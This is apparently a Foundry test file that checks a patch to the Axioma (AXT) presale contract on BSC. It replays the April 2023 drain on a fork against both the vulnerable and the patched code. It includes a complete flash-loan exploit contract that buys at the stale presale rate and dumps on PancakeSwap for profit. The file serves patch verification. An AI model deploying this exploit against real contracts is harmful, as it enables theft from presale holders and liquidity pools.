// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Axioma (AXT) presale drain (BSC, April 2023).
//
// The fix (patch/fix.diff): AxiomaPresale.buyToken() reads the AXT/WBNB PancakeSwap reserves and
// reverts with PRICE_BELOW_MARKET when the presale would hand out more AXT per BNB than the pool
// quotes, so the presale can no longer be the cheaper venue for an instant resale. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/AxiomaPresale.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-04-Axioma_exp --match-path test/Axioma_patch.sol -vv

interface IAxiomaPresalePatched {
    function buyToken() external payable;
    function rate() external view returns (uint256);
    function buyTax() external view returns (uint256);
    function owner() external view returns (address);
    function PresaleOwner() external view returns (address);
    function updateRate(uint256 newRate) external;
}

address constant AXT = 0xB6CF5b77B92a722bF34f6f5D6B1Fe4700908935E;
address constant PRESALE = 0x2C25aEe99ED08A61e7407A5674BC2d1A72B5D8E3;
address constant AXT_WBNB_PAIR = 0x6a3Fa7D2C71fd7D44BF3a2890aA257F34083c90f;
address constant PANCAKE_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant DODO_WBNB_USDT = 0xFeAFe253802b77456B4627F8c2306a9CeBb5d681;
address constant WBNB_TOKEN = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;

/// The DeFiHackLabs attack from test/Axioma_exp.sol, moved into its own contract so it can run
/// against both versions (same flash loan, same presale buy, same Pancake dump).
contract AxiomaAttacker {
    function run() external {
        uint256 flashLoanAmount = 32_500_000_000_000_000_000;
        address wbnb = DVM(DODO_WBNB_USDT)._BASE_TOKEN_();
        DVM(DODO_WBNB_USDT).flashLoan(flashLoanAmount, 0, address(this), abi.encode(DODO_WBNB_USDT, wbnb, flashLoanAmount));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata data) external {
        (, address wbnb, uint256 flashLoanAmount) = abi.decode(data, (address, address, uint256));
        // 1. buy at the presale's fixed rate
        WETH(wbnb).withdraw(flashLoanAmount);
        IAxiomaPresalePatched(PRESALE).buyToken{value: flashLoanAmount}();
        // 2. dump the AXT into the AXT/WBNB pair
        uint256 axtBalance = IERC20(AXT).balanceOf(address(this));
        IERC20(AXT).approve(PANCAKE_ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = AXT;
        path[1] = wbnb;
        IUniswapV2Router(payable(PANCAKE_ROUTER)).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            axtBalance, 0, path, address(this), block.timestamp
        );
        // 3. repay the flash loan, keep the rest
        IERC20(wbnb).transfer(msg.sender, flashLoanAmount);
    }

    fallback() external payable {}
}

contract AxiomaPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x2c25aee99ed08a61e7407a5674bc2d1a72b5d8e3.hex";
    bytes32 constant SALT = keccak256("Axioma_patch");

    IAxiomaPresalePatched constant presale = IAxiomaPresalePatched(PRESALE);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 27_620_321 - 1);
        vm.label(PRESALE, "AxiomaPresale");
        vm.label(AXT, "AXT");
        vm.label(AXT_WBNB_PAIR, "AXT/WBNB pair");
        vm.label(DODO_WBNB_USDT, "DODO WBNB/USDT DVM");
        vm.label(WBNB_TOKEN, "WBNB");
    }

    function _applyPatch() internal {
        vm.etch(PRESALE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (AxiomaAttacker) {
        return new AxiomaAttacker{salt: SALT}();
    }

    /// Control: the unpatched presale sells AXT at 300/BNB and the attacker keeps ~20.83 WBNB.
    function test_vulnerable_exploitProfits() public {
        uint256 pairWbnbBefore = IERC20(WBNB_TOKEN).balanceOf(AXT_WBNB_PAIR);
        uint256 presaleAxtBefore = IERC20(AXT).balanceOf(PRESALE);
        AxiomaAttacker attacker = _deployAttacker();
        attacker.run();
        uint256 profit = IERC20(WBNB_TOKEN).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: AXT/WBNB pair WBNB lost", pairWbnbBefore - IERC20(WBNB_TOKEN).balanceOf(AXT_WBNB_PAIR), 18);
        emit log_named_decimal_uint("vulnerable: presale AXT sold", presaleAxtBefore - IERC20(AXT).balanceOf(PRESALE), 18);
        assertGt(profit, 20 ether, "vulnerable presale should be arbitraged");
    }

    /// The patched presale: the same attack reverts at buyToken() and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 presaleAxtBefore = IERC20(AXT).balanceOf(PRESALE);
        uint256 pairWbnbBefore = IERC20(WBNB_TOKEN).balanceOf(AXT_WBNB_PAIR);
        uint256 pairAxtBefore = IERC20(AXT).balanceOf(AXT_WBNB_PAIR);
        uint256 dodoWbnbBefore = IERC20(WBNB_TOKEN).balanceOf(DODO_WBNB_USDT);

        AxiomaAttacker attacker = _deployAttacker();
        vm.expectRevert(bytes("PRICE_BELOW_MARKET"));
        attacker.run();

        emit log_named_decimal_uint("patched: presale AXT kept", IERC20(AXT).balanceOf(PRESALE), 18);
        emit log_named_decimal_uint("patched: AXT/WBNB pair WBNB kept", IERC20(WBNB_TOKEN).balanceOf(AXT_WBNB_PAIR), 18);
        assertEq(IERC20(AXT).balanceOf(PRESALE), presaleAxtBefore, "presale inventory intact");
        assertEq(IERC20(WBNB_TOKEN).balanceOf(AXT_WBNB_PAIR), pairWbnbBefore, "pool WBNB not drained");
        assertEq(IERC20(AXT).balanceOf(AXT_WBNB_PAIR), pairAxtBefore, "no AXT dumped into the pool");
        assertEq(IERC20(WBNB_TOKEN).balanceOf(DODO_WBNB_USDT), dodoWbnbBefore, "flash-loan pool unchanged");
        assertEq(IERC20(WBNB_TOKEN).balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// The patched presale still sells: once the owner prices it at or above the market
    /// (100 AXT per BNB vs the pool's ~104.5), an honest buy goes through at that rate; the
    /// stale 300 AXT/BNB rate is refused for honest buyers too.
    function test_patched_buyAtMarketRateStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 2 ether);

        assertEq(presale.rate(), 3e11, "stale rate at the fork block: 300 AXT/BNB");
        vm.prank(alice);
        vm.expectRevert(bytes("PRICE_BELOW_MARKET"));
        presale.buyToken{value: 1 ether}();

        vm.prank(presale.owner());
        presale.updateRate(1e11); // 100 AXT per BNB, dearer than the pool's ~104.5 AXT per BNB

        address presaleOwner = presale.PresaleOwner();
        uint256 ownerBnbBefore = presaleOwner.balance;
        uint256 presaleAxtBefore = IERC20(AXT).balanceOf(PRESALE);
        uint256 expected = 1 ether * 1e11 / 1e9; // 100 AXT
        uint256 tax = expected * presale.buyTax() / 100;

        vm.prank(alice);
        presale.buyToken{value: 1 ether}();

        emit log_named_decimal_uint("patched: alice bought AXT", IERC20(AXT).balanceOf(alice), 18);
        assertEq(IERC20(AXT).balanceOf(alice), expected - tax, "alice receives AXT at the presale rate");
        assertEq(presaleAxtBefore - IERC20(AXT).balanceOf(PRESALE), expected, "paid from the presale inventory");
        assertEq(presaleOwner.balance, ownerBnbBefore + 1 ether, "BNB forwarded to PresaleOwner");
    }
}
